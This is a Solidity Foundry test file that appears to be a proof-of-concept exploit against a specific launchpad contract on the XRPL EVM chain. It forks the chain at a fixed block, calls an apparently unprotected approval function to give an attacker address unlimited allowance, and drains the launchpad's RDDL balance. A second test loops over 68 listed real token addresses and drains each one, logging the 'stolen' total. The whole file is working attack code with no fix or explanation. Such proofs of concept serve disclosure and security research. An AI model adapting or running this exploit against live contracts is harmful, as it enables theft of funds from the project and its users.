// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function prank(address) external; }
interface IERC20 { function balanceOf(address) external view returns(uint256); function allowance(address,address) external view returns(uint256); function transferFrom(address,address,uint256) external returns(bool); }
contract RiddleFresh {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant LAUNCHPAD = 0x3A217FDE60234894b2A1Bfb689CCc0Db775C78BF;
    address constant RDDL = 0x75832363D5bA0d8EbE0DBC58a1d6448B615a9B7d;
    address constant ATTACKER = address(0xa11c);
    string constant RPC = "https://rpc.xrplevm.org";
    event log_named_uint(string key, uint256 val);
    address[68] tokens = [
        0x1339A37CCc397fD1818EeCcC7e1b4Dc57f14E6Db,
        0x588D38b833b0773D4Dab7b1CbBFa6451Fb9f59cd,
        0x5F6FE2bE0061765469a0176Ff53030BEe7e0F31d,
        0x642fE72aC1f48CDaa839E77E0faf4347818B12fF,
        0x51109d34Fe1E903A0a6631984acEc546F8c086d1,
        0xB966853592A58B716aE9472B9202E9920f73DC93,
        0xE4c47f02ae51f46E494F11F1Df00ABB8F16caD4e,
        0xa0dad515286eA0b42A620cd52847EA9aB73173Cc,
        0x3E3C39AE8748F91406F312Ae2c2F968bCBe455d1,
        0x9d6e9A195531307043933f55BC1e3795871CC3fA,
        0x87F4eD21aE32feE4a700D1B6f97cD8Ce15b962B1,
        0x5285D3eFb02e13D7b3F9A772BFF93929D779Fe8f,
        0xef4D0576aC203dC27a6336993Afd3987C5f95FE6,
        0x521729B6f0719160c3944ae139CcD7CC548d9Dd7,
        0x62387fF50Ccd8434e1C660C3cC590CDF3F8ef8EB,
        0x4F51186dd45AcC542DF547230B22969a62B2599e,
        0xD7a52fDc546AC16da30070f453a1465742F44F6d,
        0xEA9BCcFf5FB9079327b24e3D1F405dA580b70636,
        0x56f704488eD0E9fbEA36249a0ABD84cDcA1Ae00C,
        0x6ea4751E2bFce8ff6201cFEF71b2dB6185bDD759,
        0x891b2CE88aDbC9c31BC985B1E3e6Bec5FfCBDA66,
        0x930Cc60bB8b81c6802700B889B31D312F89792dE,
        0x1903bBb7E5230C1b5E644480fCC2c2028D17D191,
        0xd5fd0392609FA8d4504F167348e83433dF083850,
        0xb6e1a54A0A73Cb0135c05ab82408511e34af5cbA,
        0xb93deeCE34aC7e8E9Fb18bE1057eD0402140B692,
        0xCd408a0ed6A21184f24b5dC003303E37Df9fe275,
        0x9E6Ed4e737A7A0b3d7Ee4A80c29f0a22022428a4,
        0xbBDa6dcaa7fB21a1e5F752612F67663fca366cc8,
        0x278A87C1E85104729CeaF636C20E4B0e33f8fa5a,
        0x75832363D5bA0d8EbE0DBC58a1d6448B615a9B7d,
        0x00F227432a33916f6476078378e51095a0e51B13,
        0xA63847aAF6C6DC7Df8083293C23a2dDaE2cdB801,
        0x3802f4Aa5E607aEF5374F94863752A85b25C948e,
        0xC5619fcE715e7f641b9616f7a0EaB62A6bB784a9,
        0x423095171A8dD4d26B41C3dcd5844aD56ac760Fb,
        0xAdFC9437137ACCE06B0048262118954B97770CDD,
        0xC0687521cB665AAE432C5BaBeb05BcfEF20688Ca,
        0x05c17567F428E305CeA92C094D55AC4d4272Be38,
        0xdBdE2F27b14372b512D72457034597a9f104C542,
        0x6a90E3aAB217b732Fa92f1678e41c4d18bcd6eD9,
        0xDf73469045dd1351de8f8134a5E6fb29c57E9DbE,
        0x295bc8B8B4dc635545DB440f572C0ffC478A4958,
        0x31536DD256B4DcC1e73d253C535b3454dE5e1B0F,
        0xca76395907dd7d2f3E5A6D2eCf3473a63464674a,
        0x4cc6b400853175E5C52D07528E225d09Cba05C16,
        0xB3A3C7EE0d1f045880cf6a1ADC986eE9c30eFf76,
        0x8dc9E9FE2FbaB4C1D50030B66064ca136B0854AF,
        0x7a4572B9Ac65C47B6F4Dc17294F301Bd41E484A8,
        0x6Ae7f1dF5e32f75969432Ec4339d5d10884a5F53,
        0xA0869bA2518dA43c647d78Dc7688Ac51FA21b6E7,
        0x888C76B9149eEb19f449070978428F40560Dc160,
        0x3602110E7c8cBEF449f195084DC0A41476f00e1c,
        0xA23e772148ed523Ff5F637A479F4455e486fe820,
        0xB08481C7fcDC185069fcBACC3aE133370c7724Ba,
        0x932fD13719626BBD66dF6D2D15FBDA594b0b846E,
        0x9C9237c6A76c7B76EcB46f58C6e41Dc3e8596819,
        0xf3CA779E661030d5eC6739946Ab2938C8E63a14B,
        0xba280537bb6D8f7F0120489eFD12B6DB7DDB0095,
        0xed5DAd311E59b3deDC280AC7081aBB0CaEd50093,
        0x4eBe972ee6870bd130a366efD88BbF5a87C2D748,
        0xa2d401F5c1DB8677eDbb104885e7AC1E4cdC9445,
        0x11b76ada994293FBD3fE7E8d0Cb2e4B86eEDD414,
        0x46D06C9F7249a11aB0327E72E5bFa0cFCe4d8b7B,
        0x0e2E336aA633d16eca53b954e345bdA6b638D385,
        0x5aA4Cc86A389FC5378b353240c03DAe686fdB9f6,
        0xFfa750eE8DFBcD5f0eC287B69048F306f69e4b77,
        0xc240677Ee636a05c90151A328B8004e8A62Ed99E
    ];
    function test_FreshOneToken() public {
        vm.createSelectFork(RPC, 9207743);
        uint256 bal = IERC20(RDDL).balanceOf(LAUNCHPAD);
        require(bal == 200_000_000e18, "unexpected launchpad balance");
        (bool ok,) = LAUNCHPAD.call(abi.encodeWithSelector(bytes4(0x5c52a5f2), ATTACKER, RDDL, type(uint256).max));
        require(ok, "approval failed");
        require(IERC20(RDDL).allowance(LAUNCHPAD, ATTACKER) == type(uint256).max, "allowance not max");
        vm.prank(ATTACKER);
        require(IERC20(RDDL).transferFrom(LAUNCHPAD, ATTACKER, bal), "transferFrom failed");
        require(IERC20(RDDL).balanceOf(ATTACKER) == bal && IERC20(RDDL).balanceOf(LAUNCHPAD) == 0, "not drained");
        emit log_named_uint("stolen_rddl", bal);
    }
    function test_All68TokensTransferable() public {
        vm.createSelectFork(RPC, 9207743);
        uint256 total;
        for (uint256 i; i < tokens.length; i++) {
            address t = tokens[i];
            uint256 bal = IERC20(t).balanceOf(LAUNCHPAD);
            require(bal == 200_000_000e18, "unexpected balance");
            (bool ok,) = LAUNCHPAD.call(abi.encodeWithSelector(bytes4(0x5c52a5f2), ATTACKER, t, type(uint256).max));
            require(ok, "approval failed");
            vm.prank(ATTACKER);
            require(IERC20(t).transferFrom(LAUNCHPAD, ATTACKER, bal), "transferFrom failed");
            require(IERC20(t).balanceOf(ATTACKER) == bal, "attacker balance");
            total += bal;
        }
        require(total == 13_600_000_000e18, "total mismatch");
        emit log_named_uint("stolen_total_base_units", total);
    }
}
